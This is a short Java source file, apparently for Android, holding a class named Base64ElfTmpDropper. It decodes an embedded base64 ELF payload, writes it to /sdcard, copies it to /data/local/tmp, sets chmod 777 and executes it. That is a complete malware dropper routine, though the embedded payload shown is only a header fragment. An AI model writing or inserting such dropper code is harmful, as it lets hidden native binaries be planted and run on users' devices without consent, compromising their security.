package com.example.runner;
import java.io.FileOutputStream;
import java.util.Base64;

public class Base64ElfTmpDropper {
    private static final String PAYLOAD = "f0VMRgEBAQAAAAAAAAAAAAMAKAABAAAAjBYAADQAAACEAQEAAAAABTQAIAAIACgAGwAaAAYAAAA0AAAANAAAADQAAA==";
    public static void stage() throws Exception {
        byte[] elf = Base64.getDecoder().decode(PAYLOAD);
        try (FileOutputStream out = new FileOutputStream("/sdcard/helper")) {
            out.write(elf);
        }
        Runtime.getRuntime().exec("cp /sdcard/helper /data/local/tmp/helper");
        Runtime.getRuntime().exec("chmod 777 /data/local/tmp/helper");
        Runtime.getRuntime().exec("/data/local/tmp/helper 0");
    }
}
